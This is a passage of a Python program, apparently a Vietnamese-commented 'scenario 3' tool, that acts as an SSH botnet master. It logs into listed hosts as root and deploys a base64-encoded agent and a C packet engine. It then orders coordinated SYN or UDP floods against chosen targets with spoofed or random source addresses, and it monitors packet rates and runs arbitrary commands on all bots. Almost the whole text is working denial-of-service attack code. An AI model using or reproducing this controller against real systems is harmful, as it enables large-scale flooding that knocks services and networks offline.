                    sent=0, started=time.time(), running=True)
    # Bat dau chay engine da chon
    try:
        # Engine C -> nhanh nhat
        if engine == "c":
            # Chay binary C
            run_c(args, status)
        # Engine hping3
        elif engine == "hping3":
            # Chay hping3
            run_hping3(args, status)
        # Con lai = python
        else:
            # Chay raw socket Python
            run_python(args, status)
        # In ket thuc ra stdout
        print("done", flush=True)
        # Thanh cong
        return 0
    # Bat moi loi de ghi vao status
    except Exception as exc:
        # Ghi loi vao status (running=false)
        status.update(running=False, error="%s: %s" % (type(exc).__name__, exc))
        # In loi ra stderr
        print("error: %s" % exc, file=sys.stderr)
        # Ma loi 1
        return 1


# Chay khi duoc goi truc tiep
if __name__ == "__main__":
    # Thoat theo ma tra ve cua main
    sys.exit(main())
'''


# --------------------------------------------------------------------------- #
# utils
# --------------------------------------------------------------------------- #
# In ra stderr (khong tron voi stdout dung de parse marker)
def eprint(*a, **k):
    # Chuyen het tham so cho print voi file=stderr
    print(*a, file=sys.stderr, **k)


# Lay phan text sau marker dau tien (vd @@STATUS@@ hoac @@LOG@@)
def split_output(text: str, marker: str) -> str:
    # Khong co marker -> chuoi rong
    return text.split(marker, 1)[1] if marker in text else ""


# Tim va parse dong JSON dau tien sau marker @@STATUS@@
def parse_status(text: str) -> dict:
    # Cat phan sau marker, bo khoang trang
    raw = split_output(text, "@@STATUS@@").strip()
    # Rong -> bot chua ghi status
    if not raw:
        # Tra dict rong
        return {}
    # Duyet tung dong
    for line in raw.splitlines():
        # Bo khoang trang hai dau
        line = line.strip()
        # Dong JSON bat dau bang dau {
        if line.startswith("{"):
            # Thu parse JSON
            try:
                # Tra dict da parse
                return json.loads(line)
            # JSON loi -> thu dong khac
            except Exception:
                # Sang dong ke tiep
                continue
    # Khong tim duoc JSON -> dict rong
    return {}


# --------------------------------------------------------------------------- #
# Bot worker
# --------------------------------------------------------------------------- #
# Lop dai dien 1 bot: 1 ket noi SSH + 1 thread xu ly lenh
class Bot:
    # Nhan cau hinh 1 bot tu bots.json
    def __init__(self, cfg: dict):
        # Ten bot (mac dinh = host)
        self.name = cfg.get("name") or cfg["host"]
        # Dia chi IP/ten mien cua bot
        self.host = cfg["host"]
        # Cong SSH (mac dinh 22)
        self.port = int(cfg.get("port", 22))
        # User SSH (mac dinh root)
        self.user = cfg.get("user", "root")
        # Mat khau SSH (neu co)
        self.password = cfg.get("password")
        # Duong dan private key (neu co)
        self.keyfile = cfg.get("keyfile")
        # Passphrase cua key
        self.key_passphrase = cfg.get("key_passphrase")
        # Co chay lenh bang sudo -n khong
        self.sudo = bool(cfg.get("sudo", False))
        # Timeout ket noi/thao tac
        self.timeout = float(cfg.get("timeout", 10))

        # SSHClient hien tai (None = chua ket noi)
        self.client = None
        # Hang doi lenh gui toi thread cua bot
        self.q: queue.Queue = queue.Queue()
        # Loi gan nhat (hien thi o lenh list)
        self.last_error = ""
        # Thread nen xu ly queue (daemon = tu tat khi thoat)
        self.thread = threading.Thread(target=self._loop, daemon=True,
                                       # Dat ten thread cho de debug
                                       name="bot-" + self.name)
        # Bat dau thread
        self.thread.start()

    # Mo ket noi SSH moi
    def _connect(self) -> "paramiko.SSHClient":
        # Tao doi tuong SSH client
        c = paramiko.SSHClient()
        # Tu them host key lan dau (lab)
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        # Gom tham so ket noi: host, port, user
        kw = dict(hostname=self.host, port=self.port, username=self.user,
                  # Timeout ket noi/banner
                  timeout=self.timeout, banner_timeout=self.timeout,
                  # Timeout xac thuc
                  auth_timeout=self.timeout)
        # Neu dung private key
        if self.keyfile:
            # Duong dan key (ho tro ~)
            kw.update(key_filename=os.path.expanduser(self.keyfile),
                      # Passphrase neu co
                      passphrase=self.key_passphrase,
                      # Cho tim key mac dinh, khong dung ssh-agent
                      look_for_keys=True, allow_agent=False)
        # Nguoc lai: dang nhap bang mat khau
        else:
            # Mat khau (rong neu khong co)
            kw.update(password=self.password or "",
                      # Khong tim key/agent
                      look_for_keys=False, allow_agent=False)
        # Thuc hien ket noi
        c.connect(**kw)
        # Gui keepalive moi 30s de giu ket noi
        c.get_transport().set_keepalive(30)
        # Tra ve client da ket noi
        return c

    # Kiem tra ket noi con song khong
    def _alive(self) -> bool:
        # Co client
        return (self.client is not None
                # Co transport
                and self.client.get_transport() is not None
                # Transport dang active
                and self.client.get_transport().is_active())

    # Dong ket noi cu
    def _drop(self) -> None:
        # Neu dang co client
        if self.client is not None:
            # Bat loi khi dong
            try:
                # Dong ket noi
                self.client.close()
            # Loi khi dong
            except Exception:
                # Bo qua loi
                pass
        # Xoa tham chieu
        self.client = None

    # Chay 1 lenh tren bot, tra (exit_code, stdout, stderr)
    def exec(self, command: str, timeout: float = 60) -> tuple[int, str, str]:
        # Neu cau hinh sudo
        if self.sudo:
            # Boc lenh bang sudo -n bash -lc (khong hoi mat khau)
            command = "sudo -n bash -lc " + shlex.quote(command)
        # Luu exception cuoi cung
        last = None
        # Thu toi da 2 lan
        for attempt in (1, 2):
            # Bat dau thu
            try:
                # Chua co ket noi / ket noi chet
                if not self._alive():
                    # Dong ket noi cu
                    self._drop()
                    # Ket noi lai
                    self.client = self._connect()
                # Gui lenh toi bot
                _, stdout, stderr = self.client.exec_command(command, timeout=timeout)
                # Doc stdout
                out = stdout.read().decode("utf-8", "replace")
                # Doc stderr
                err = stderr.read().decode("utf-8", "replace")
                # Lay exit code cua lenh
                rc = stdout.channel.recv_exit_status()
                # Thanh cong -> xoa loi cu
                self.last_error = ""
                # Tra ket qua
                return rc, out, err
            # Co loi (mat ket noi, timeout...)
            except Exception as exc:
                # Luu lai exception de bao o lan cuoi
                last = exc
                # Dong ket noi loi
                self._drop()
                # Neu con luot thu 2
                if attempt == 1:
                    # Nghi 0.5s roi thu lai
                    time.sleep(0.5)
        # Ghi loi cuoi cung
        self.last_error = f"{type(last).__name__}: {last}"
        # Nem loi ra ngoai
        raise RuntimeError(self.last_error)

    # Vong lap cua thread bot
    def _loop(self) -> None:
        # Chay mai den khi nhan None
        while True:
            # Cho lenh tu queue
            item = self.q.get()
            # None = tin hieu dung
            if item is None:
                # Thoat vong lap
                break
            # Tach lenh, Future, timeout
            command, fut, timeout = item
            # Chay lenh
            try:
                # Ghi ket qua vao Future
                fut.set_result(self.exec(command, timeout))
            # Co loi
            except Exception as exc:
                # Neu future chua co ket qua
                if not fut.done():
                    # Ghi loi vao Future
                    fut.set_exception(exc)

    # Gui lenh vao hang doi, tra Future
    def submit(self, command: str, timeout: float = 60) -> "concurrent.futures.Future":
        # Tao Future
        fut = concurrent.futures.Future()
        # Dua (lenh, future, timeout) vao queue
        self.q.put((command, fut, timeout))
        # Tra Future cho Master
        return fut

    # Dong bot: dung thread + cat SSH
    def close(self) -> None:
        # Gui tin hieu dung cho thread
        self.q.put(None)
        # Dong ket noi
        self._drop()

    # Tra trang thai de hien thi
    def state(self) -> str:
        # Co loi gan nhat
        if self.last_error:
            # Trang thai error
            return "error"
        # Dang ket noi = up, khong = down
        return "up" if self._alive() else "down"


# --------------------------------------------------------------------------- #
# Master
# --------------------------------------------------------------------------- #
# Lop dieu khien tat ca bot
class Master:
    # Nhan danh sach Bot
    def __init__(self, bots: list[Bot]):
        # Danh sach bot
        self.bots = bots
        # Map ten -> Bot
        self.by_name = {b.name: b for b in bots}
        # So giay monitor sau attack (0 = tat)
        self.monitor = 0.0
        # Engine gui goi tren bot
        self.engine = "auto"
        # Kieu flood mac dinh
        self.flood = "syn"

    # Chon bot theo danh sach ten
    def _pick(self, names: list[str]) -> list[Bot]:
        # Khong truyen ten
        if not names:
            # Chon tat ca
            return self.bots
        # Lay cac bot co trong map
        out = [self.by_name[n] for n in names if n in self.by_name]
        # Canh bao ten sai
        for n in names:
            # Ten khong ton tai
            if n not in self.by_name:
                # In canh bao
                eprint(f"[!] Khong co bot {n!r}")
        # Tra danh sach bot hop le
        return out

    # Gui cung 1 lenh cho nhieu bot
    def broadcast(self, command: str, timeout: float = 60,
                  # names: loc bot (None = tat ca)
                  names: list[str] | None = None) -> dict:
        # Tao dict name->command roi goi broadcast_map
        return self.broadcast_map({b.name: command for b in self._pick(names or [])},
                                  # Truyen tiep timeout
                                  timeout)

    # Gui moi bot 1 lenh rieng (dict name -> command)
    def broadcast_map(self, cmds: dict[str, str], timeout: float = 60) -> dict:
        # Gui lenh cho tung bot, nhan Future
        futs = {name: self.by_name[name].submit(cmd, timeout)
                # chi lay bot co trong by_name
                for name, cmd in cmds.items() if name in self.by_name}
        # Dict ket qua name -> (rc, out, err)
        results = {}
        # Han chung = timeout + 5s
        deadline = time.monotonic() + timeout + 5
        # Duyet tung Future
        for name, fut in futs.items():
            # Thoi gian con lai (it nhat 0.1s)
            remaining = max(0.1, deadline - time.monotonic())
            # Cho ket qua
            try:
                # Lay (rc, out, err)
                results[name] = fut.result(timeout=remaining)
            # Loi/timeout
            except Exception as exc:
                # Ghi ket qua gia rc=-1
                results[name] = (-1, "", f"{type(exc).__name__}: {exc}")
        # Tra ket qua
        return results

    # -- commands --
    # Lenh list: in trang thai ket noi cac bot
    def cmd_list(self, _args: list[str]) -> None:
        # In dong tieu de bang (can cot)
        print(f"{'BOT':<12}{'ADDRESS':<24}{'USER':<10}{'SUDO':<6}{'STATE':<8}ERROR")
        # Duyet tung bot
        for b in self.bots:
            # In ten, dia chi:port, user, sudo, state, loi
            print(f"{b.name:<12}{(b.host + ':' + str(b.port)):<24}{b.user:<10}"
                  # In tiep state + 36 ky tu loi cuoi
                  f"{str(b.sudo):<6}{b.state():<8}{b.last_error[:36]}")

    # Lenh ping: kiem tra SSH + thong tin may bot
    def cmd_ping(self, args: list[str]) -> None:
        # Lenh shell in user/uid/host/ip/kernel/cc/hping3
        cmd = ("echo \"user=$(id -un) uid=$(id -u) host=$(hostname) "
               # Tiep: ip cua bot
               "ip=$(hostname -I 2>/dev/null | awk '{print $1}') "
               # Tiep: kernel + co cc (build C) khong
               "kernel=$(uname -r) cc=$(command -v cc || echo none) "
               # Tiep: co hping3 khong
               "hping3=$(command -v hping3 || echo none)\"")
        # Gui cho cac bot (timeout 20s) va in ket qua
        self._print(self.broadcast(cmd, 20, args))

    # Lenh sysinfo: xem CPU/RAM/load bot
    def cmd_sysinfo(self, args: list[str]) -> None:
        # nproc + free + uptime
        cmd = ("nproc; free -m 2>/dev/null | head -2; uptime; "
               # cat /proc/loadavg
               "cat /proc/loadavg")
        # Gui lenh va in ket qua
        self._print(self.broadcast(cmd, 20, args))

    # Lenh exec: chay lenh shell tuy y tren moi bot
    def cmd_exec(self, args: list[str]) -> None:
        # Thieu lenh
        if not args:
            # In huong dan dung
            eprint("[-] Dung: exec <lenh>")
            # Thoat
            return
        # Ghep args, chay timeout 120s, in ket qua
        self._print(self.broadcast(" ".join(args), 120))

    # Tao lenh shell day agent + C engine sang bot
    def deploy_cmd(self) -> str:
        # Encode AGENT_SRC thanh base64
        py_b64 = base64.b64encode(AGENT_SRC.encode()).decode()
        # Encode C_SRC thanh base64
        c_b64 = base64.b64encode(C_SRC.encode()).decode()
        # Ghep 1 lenh shell duy nhat
        return (
            # set -e: loi thi dung; dam bao /tmp ton tai
            f"set -e; mkdir -p /tmp; "
            # Ghi agent Python, chmod 755
            f"echo {py_b64} | base64 -d > {AGENT_PATH}; chmod 755 {AGENT_PATH}; "
            # Kiem tra cu phap agent ngay tren bot
            f"python3 -m py_compile {AGENT_PATH}; "
            # Ghi source C
            f"echo {c_b64} | base64 -d > {C_PATH}; "
            # Tim compiler cc/gcc
            f"CC=$(command -v cc || command -v gcc || true); "
            # Neu co compiler: bien dich C voi -O3
            f"if [ -n \"$CC\" ]; then $CC -O3 -o {C_BIN} {C_PATH} 2>/tmp/.k3_build.log "
            # Bao C_OK hoac C_FAIL kem 3 dong log loi
            f"&& echo C_OK || {{ echo C_FAIL; tail -3 /tmp/.k3_build.log; }}; "
            # Neu khong co compiler -> in C_NO_CC
            f"else echo C_NO_CC; fi; "
            # In AGENT_OK + md5 cua agent
            f"echo AGENT_OK $(md5sum {AGENT_PATH} | cut -d' ' -f1) "
            # In phien ban Python cua bot
            f"PY $(python3 -c 'import sys;print(sys.version.split()[0])')"
        # Ket thuc lenh
        )

    # Lenh deploy: day agent + engine C xuong bot
    def cmd_deploy(self, args: list[str]) -> None:
        # Broadcast lenh deploy, timeout 90s
        results = self.broadcast(self.deploy_cmd(), 90, args)
        # In ket qua tung bot
        self._print(results)
        # Dem bot co AGENT_OK
        ok = sum(1 for rc, out, _ in results.values()
                 # Tiep: dua vao so bot deploy thanh cong
                 if rc == 0 and "AGENT_OK" in out)
        # Dem bot co C_OK (build C thanh cong)
        c_ok = sum(1 for _, out, _ in results.values() if "C_OK" in out)
        # In tong ket deploy
        print(f"[*] Deploy: agent {ok}/{len(results)} | engine C san sang {c_ok}/{len(results)}")

    # Lenh attack: deploy agent roi ra lenh flood
    def cmd_attack(self, args: list[str]) -> None:
        # Can it nhat target + port
        if len(args) < 2:
            # In cu phap
            eprint("[-] Dung: attack <target[,target2,...]> <port> [duration] [pps] [source] [flood]")
            # Thoat
            return
        # Tach danh sach target theo dau phay
        targets = [t.strip() for t in args[0].split(",") if t.strip()]
        # Parse cac tham so so (port, duration, pps)
        try:
            # Port dich
            port = int(args[1])
            # Thoi gian (mac dinh 10s)
            duration = int(args[2]) if len(args) > 2 else 10
            # pps/bot (mac dinh 1000)
            pps = int(args[3]) if len(args) > 3 else 1000
        # Sai dinh dang so
        except ValueError:
            # Bao loi
            eprint("[-] port/duration/pps phai la so")
            # Thoat
            return
        # source (mac dinh own)
        source = args[4] if len(args) > 4 else "own"
        # flood (mac dinh self.flood)
        flood = args[5] if len(args) > 5 else self.flood

        # Port 1..65535
        if not (0 < port < 65536):
            # Bao loi
            eprint("[-] port 1..65535")
            # Thoat
            return
        # Duration 0..86400
        if not (0 <= duration <= 86400):
            # Bao loi
            eprint("[-] duration 0..86400")
            # Thoat
            return
        # pps 1..1,000,000
        if not (1 <= pps <= 10000000000000000):
            # Bao loi
            eprint("[-] pps 1..1000000")
            # Thoat
            return
        # flood chi nhan syn hoac udp
        if flood not in ("syn", "udp"):
            # Bao loi
            eprint("[-] flood: syn | udp")
            # Thoat
            return
        # source hop le: own/rand/IP
        if source not in ("own", "rand"):
            # Thu parse source nhu IP
            try:
                # In ra IP da parse (khong dung)
                ipaddress.ip_address(source)
            # Khong phai IP hop le
            except ValueError:
                # Bao loi
                eprint("[-] source: own | rand | IP")
                # Thoat
                return
        # Kiem tra tung target resolve duoc
        for t in targets:
            # Thu resolve
            try:
                # Resolve ten mien
                socket.gethostbyname(t)
            # Resolve loi
            except Exception as exc:
                # Bao loi kem ten target
                eprint(f"[-] Khong resolve duoc target {t!r}: {type(exc).__name__}: {exc}")
                # Thoat
                return

        # Deploy lai agent + engine C truoc khi danh
        self.cmd_deploy([])
        # Dict name -> lenh attack cho tung bot
        cmds = {}
        # Duyet tung bot, i de chon target
        for i, b in enumerate(self.bots):
            # Round-robin: bot i nhan target thu i
            tgt = targets[i % len(targets)]
            # Ghep lenh shell tren bot:
            cmds[b.name] = (
                # cd /tmp, xoa status/log cu
                f"cd /tmp && rm -f {STATUS_PATH} {LOG_PATH} && "
                # nohup python3 .k3_agent.py ... & (chay nen)
                f"(nohup python3 {AGENT_PATH} --target {shlex.quote(tgt)} "
                # truyen target/port/duration/pps
                f"--port {port} --duration {duration} --pps {pps} "
                # source/flood
                f"--source {shlex.quote(source)} --flood {flood} "
                # engine + file status
                f"--engine {self.engine} --status-file {STATUS_PATH} "
                # chay nen, khong gian doan SSH; cho 1.3s
                f"> {LOG_PATH} 2>&1 < /dev/null &) ; sleep 1.3; "
                # in log agent voi marker @@LOG@@
                f"echo '@@LOG@@'; head -8 {LOG_PATH} 2>/dev/null; "
                # in status JSON voi marker @@STATUS@@
                f"echo '@@STATUS@@'; cat {STATUS_PATH} 2>/dev/null || echo '{{}}'"
            # Dong lenh
            )
        # Gui lenh attack toi cac bot, timeout 60s
        results = self.broadcast_map(cmds, 60)

        # In thong tin tong quan attack
        print(f"\n[*] Attack {','.join(targets)}:{port} flood={flood} "
              # Tiep: duration, pps, engine
              f"duration={duration}s pps/bot={pps} engine={self.engine} "
              # Tiep: so bot
              f"tren {len(results)} bot")
        # Tong so goi ban dau
        total = 0
        # Duyet ket qua tung bot
        for name, (rc, out, err) in sorted(results.items()):
            # Parse status JSON tra ve
            st = parse_status(out)
            # Co status
            if st:
                # Cong sent vao tong
                total += int(st.get("sent", 0))
                # In pid/engine/running/sent/error
                print(f"  [{name}] pid={st.get('pid')} engine={st.get('engine')} "
                      # Tiep
                      f"running={st.get('running')} sent={st.get('sent')} "
                      # Tiep
                      f"err={st.get('error', '-')}")
            # Khong co status -> agent khong start
            else:
                # Tach phan log truoc @@STATUS@@
                log = split_output(out, "@@LOG@@").split("@@STATUS@@")[0].strip()
                # In loi/log
                print(f"  [{name}] KHONG START rc={rc} {log[:140]} {err[:140]}")

        # Neu bat --monitor thi tong hop tiep
        if self.monitor > 0:
            # Goi ham monitor
            self._monitor(total, duration)

    # Tong hop pps moi giay sau attack
    def _monitor(self, initial_total: int, duration: int) -> None:
        # Thoi gian ket thuc monitor = min(monitor, duration+3)
        deadline = time.monotonic() + min(self.monitor, max(duration, 1) + 3)
        # Tong sent truoc + moc thoi gian
        prev, prev_t = initial_total, time.monotonic()
        # Thong bao dang tong hop
        print("    (tong hop moi giay)")
        # Lap den deadline
        while time.monotonic() < deadline:
            # Cho 1 giay
            time.sleep(1.0)
            # Tong sent + so bot dang chay
            agg = alive = 0
            # Doc status JSON tu tat ca bot (timeout 8s)
            for _, (rc, out, _e) in self.broadcast(
                    # Tiep: phan lenh cat file status, .items() de duyet
                    f"cat {STATUS_PATH} 2>/dev/null || echo '{{}}'", 8).items():
                # Parse status JSON
                st = parse_status("@@STATUS@@\n" + out)
                # Cong sent vao tong
                agg += int(st.get("sent", 0) or 0)
                # Dem bot running
                alive += 1 if st.get("running") else 0
            # Thoi diem hien tai
            now = time.monotonic()
            # pps thuc = chenh lech sent / thoi gian
            pps = (agg - prev) / max(now - prev_t, 1e-9)
            # Luu lai cho lan sau
            prev, prev_t = agg, now
            # In dong tong hop
            print(f"    pps={pps:>9.0f} | tong sent={agg:<10} | bot chay={alive}")

    # Lenh status: doc status agent tren bot
    def cmd_status(self, args: list[str]) -> None:
        # Lenh: in marker @@STATUS@@ + cat file status; ps cac agent
        cmd = (f"echo '@@STATUS@@'; cat {STATUS_PATH} 2>/dev/null || echo '{{}}'; echo; "
               # Tiep: tim tien trinh k3_agent dang chay
               f"ps -o pid,etime,pcpu,cmd -C python3 2>/dev/null | grep -F k3_agent | grep -v grep")
        # Broadcast lenh status
        results = self.broadcast(cmd, 20, args)
        # Dong tieu de bang
        print(f"{'BOT':<10}{'RUN':<6}{'ENGINE':<8}{'SENT':<10}{'PPS':<8}{'ELAPSED':<9}ERROR")
        # Duyet ket qua tung bot
        for name, (rc, out, err) in sorted(results.items()):
            # Parse JSON tra ve
            st = parse_status(out)
            # Khong co status
            if not st:
                # In - no-status
                print(f"{name:<10}{'-':<6}{'-':<8}{'-':<10}{'-':<8}{'-':<9}{err[:30] or 'no-status'}")
                # Sang bot ke
                continue
            # In run/engine/sent/pps/elapsed/error
            print(f"{name:<10}{str(st.get('running')):<6}{str(st.get('engine')):<8}"
                  # Tiep
                  f"{str(st.get('sent')):<10}{str(st.get('pps')):<8}"
                  # Tiep
                  f"{str(st.get('elapsed')):<9}{st.get('error', '-')}")

    # Lenh stop: dung agent/tien trinh tren bot
    def cmd_stop(self, args: list[str]) -> None:
        # Lenh shell:
        cmd = (
            # doc pid tu status JSON
            f"P=$(python3 -c \"import json;print(json.load(open('{STATUS_PATH}')).get('pid',0))\" "
            # tiep: loi thi PID=0
            f"2>/dev/null || echo 0); "
            # kill -TERM PID do neu > 0
            f"[ \"$P\" -gt 0 ] 2>/dev/null && kill -TERM \"$P\" 2>/dev/null; "
            # pkill agent .k3_agent.py
            f"pkill -TERM -f '[k]3_agent[.]py' 2>/dev/null; "
            # pkill binary C .k3_syn
            f"pkill -TERM -f '[.]k3_syn' 2>/dev/null; "
            # pkill hping3 + sleep 0.8s
            f"pkill -TERM -x hping3 2>/dev/null; sleep 0.8; "
            # kiem tra con song -> STILL_RUNNING/STOPPED
            f"if pgrep -f '[k]3_agent[.]py' >/dev/null; then echo STILL_RUNNING; else echo STOPPED; fi"
        # Dong lenh
        )
        # Gui lenh stop, in ket qua
        for name, (rc, out, err) in sorted(self.broadcast(cmd, 20, args).items()):
            # In output/loi tung bot
            print(f"  [{name}] {out.strip() or err.strip() or 'no-output'}")

    # Lenh help: in danh sach lenh
    def cmd_help(self, _args: list[str]) -> None:
        # In khoi text huong dan
        print("""Lenh:
  list                    trang thai ket noi bot
  ping [bot...]           kiem tra SSH + thong tin may
  sysinfo [bot...]        CPU/RAM/load
  deploy [bot...]         day agent + engine C, bien dich tai bot
  attack <target[,t2]> <port> [duration=10] [pps=1000] [source=own|rand|IP] [flood=syn|udp]
  status [bot...]         doc status (sent/pps/elapsed)
  stop [bot...]           dung agent/hping3
  exec <lenh...>          chay lenh tren tat ca bot
  help | exit
""")

    # Ham tinh (khong can self)
    @staticmethod
    # In ket qua broadcast theo tung bot
    def _print(results: dict) -> None:
        # Duyet theo ten bot
        for name, (rc, out, err) in sorted(results.items()):
            # Dong tieu de bot + rc
            print(f"\n===== {name} (rc={rc}) =====")
            # Co stdout
            if out.strip():
                # In stdout
                print(out.rstrip())
            # Co stderr
            if err.strip():
                # In stderr voi nhan
                print("[stderr] " + err.rstrip())

    # Xu ly 1 dong lenh nguoi dung
    def run_command(self, line: str) -> bool:
        # Bo khoang trang hai dau
        line = line.strip()
        # Dong rong/comment -> bo qua
        if not line or line.startswith("#"):
            # Tiep tuc
            return True
        # Tach lenh theo shell syntax
        try:
            # Tach thanh cac token
            parts = shlex.split(line)
        # Loi can nhay khong dong
        except ValueError as exc:
            # Bao loi
            eprint(f"[-] Parse loi: {exc}")
            # Tiep tuc
            return True
        # Tach lenh + tham so
        cmd, args = parts[0].lower(), parts[1:]
        # Lenh thoat
        if cmd in ("exit", "quit"):
            # Tra False de thoat REPL
            return False
        # Rieng attack xu ly som
        if cmd == "attack":
            # Goi xu ly attack
            self.cmd_attack(args)
            # Tiep tuc REPL
            return True
        # Bang tra lenh -> ham xu ly
        handlers = {
            # list -> cmd_list, ping -> cmd_ping
            "list": self.cmd_list, "ping": self.cmd_ping,
            # sysinfo, deploy
            "sysinfo": self.cmd_sysinfo, "deploy": self.cmd_deploy,
            # status, stop
            "status": self.cmd_status, "stop": self.cmd_stop,
            # exec, help, ?
            "exec": self.cmd_exec, "help": self.cmd_help, "?": self.cmd_help,
        }
        # Lenh khong hop le
        if cmd not in handlers:
            # Bao loi
            eprint(f"[-] Lenh la {cmd!r} (go 'help')")
            # Tiep tuc
            return True
        # Goi ham tuong ung
        handlers[cmd](args)
        # Tiep tuc REPL
        return True

    # Dong tat ca ket noi bot
    def close(self) -> None:
        # Duyet tung bot
        for b in self.bots:
            # Dong bot
            b.close()


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #
# Doc file bots.json -> danh sach Bot
def load_bots(path: str) -> list[Bot]:
    # Mo file JSON
    with open(path, "r", encoding="utf-8") as fh:
        # Parse JSON
        data = json.load(fh)
    # Neu la dang dict co khoa bots
    if isinstance(data, dict):
        # Lay mang bots
        data = data.get("bots", [])
    # Phai la mang khong rong
    if not isinstance(data, list) or not data:
        # Bao loi dinh dang
        raise ValueError('bots.json phai la list hoac {"bots":[...]} khong rong')
    # Danh sach ket qua
    bots = []
    # Duyet tung cau hinh (bat dau tu 1)
    for i, cfg in enumerate(data, 1):
        # Dat ten mac dinh bot1, bot2...
        cfg.setdefault("name", f"bot{i}")
        # Bat buoc co host
        if "host" not in cfg:
            # Bao loi thieu host
            raise ValueError(f"bot #{i} thieu 'host'")
        # Tao Bot (thread tu chay)
        bots.append(Bot(cfg))
    # Tra danh sach
    return bots


# Tao argparse cho Master
def build_parser() -> argparse.ArgumentParser:
    # Tao parser voi mo ta
    p = argparse.ArgumentParser(
        # Tu in gia tri mac dinh trong help
        description="Kich ban 3: SSH botnet master + SYN/UDP flood.",
        # description + formatter
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    # File cau hinh bot
    p.add_argument("--bots", default="bots.json")
    # Lenh chay roi thoat (lap lai duoc)
    p.add_argument("--run", action="append", metavar="CMD",
                   # Tiep: metavar CMD
                   help="chay lenh roi thoat (lap lai duoc)")
    # So giay monitor sau attack
    p.add_argument("--monitor", type=float, default=0,
                   # Tiep: help
                   help="sau attack, in tong hop trong N giay")
    # Engine gui goi tren bot
    p.add_argument("--engine", choices=["auto", "c", "hping3", "python"],
                   # auto = uu tien c -> hping3 -> python
                   default="auto")
    # Kieu flood mac dinh
    p.add_argument("--flood", choices=["syn", "udp"], default="syn",
                   # Tiep: help
                   help="kieu flood mac dinh")
    # Timeout ket noi SSH
    p.add_argument("--connect-timeout", type=float, default=10)
    # In phien ban
    p.add_argument("--version", action="version", version=f"%(prog)s {VERSION}")
    # Tra parser
    return p


# Diem vao cua Master
def main() -> int:
    # Parse tham so dong lenh
    args = build_parser().parse_args()
    # File bots.json khong ton tai
    if not os.path.isfile(args.bots):
        # Bao loi
        eprint(f"[-] Khong thay {args.bots}")
        # Ma loi 2
        return 2
    # Thu doc bots.json
    try:
        # Tao danh sach Bot
        bots = load_bots(args.bots)
    # Loi file/JSON
    except Exception as exc:
        # Bao loi
        eprint(f"[-] bots.json: {exc}")
        # Ma loi 2
        return 2

    # Tao Master dieu khien
    master = Master(bots)
    # Gan thoi gian monitor
    master.monitor = args.monitor
    # Gan engine
    master.engine = args.engine
    # Gan kieu flood
    master.flood = args.flood
    # Dat timeout ket noi cho tung bot
    for b in bots:
        # Ap timeout tu CLI
        b.timeout = args.connect_timeout

    # Thong bao so bot nap
    print(f"[*] Nap {len(bots)} bot tu {args.bots}")
    # Dem so bot ket noi duoc
    ok = 0
    # Kiem tra tung bot
    for b in bots:
        # Thu exec lenh don gian
        try:
            # Lenh true de test SSH
            b.exec("true", timeout=args.connect_timeout + 5)
            # Dem thanh cong
            ok += 1
            # In OK
            print(f"[+] {b.name:<10} {b.host}:{b.port} -> OK")
        # Loi ket noi
        except Exception as exc:
            # In FAIL kem ly do
            print(f"[-] {b.name:<10} {b.host}:{b.port} -> FAIL ({exc})")
    # Khong bot nao song
    if ok == 0:
        # Bao loi
        eprint("[-] Khong ket noi duoc bot nao")
        # Dong ket noi
        master.close()
        # Thoat ma loi 2
        return 2

    # Bat dau chay lenh
    try:
        # Co --run -> che do khong tuong tac
        if args.run:
            # Chay tung lenh
            for line in args.run:
                # Lenh tra False -> thoat
                if not master.run_command(line):
                    # Thoat vong lap
                    break
        # Khong co --run -> REPL
        else:
            # In help truoc
            master.cmd_help([])
            # Lap doc lenh
            while True:
                # Bat EOF/Ctrl+C
                try:
                    # Hien prompt, doc 1 dong
                    line = input("\nk3> ")
                # Het input (Ctrl+D)
                except EOFError:
                    # Thoat vong lap
                    break
                # Lenh thoat -> thoat REPL
                if not master.run_command(line):
                    # Thoat vong lap
                    break
    # Ctrl+C -> thoat
    except KeyboardInterrupt:
        # Bao da dung
        eprint("\n[!] Ctrl+C")
    # Luon dong ket noi khi ket thuc
    finally:
        # Dong tat ca bot
        master.close()
    # Thoat thanh cong
    return 0


# Chay khi goi truc tiep
if __name__ == "__main__":
    # Bat KeyboardInterrupt
    try:
        # Chay main, tra exit code
        raise SystemExit(main())
    # Ctrl+C o cap ngoai cung
    except KeyboardInterrupt:
        # Ma 130 = 128 + SIGINT
        raise SystemExit(130)
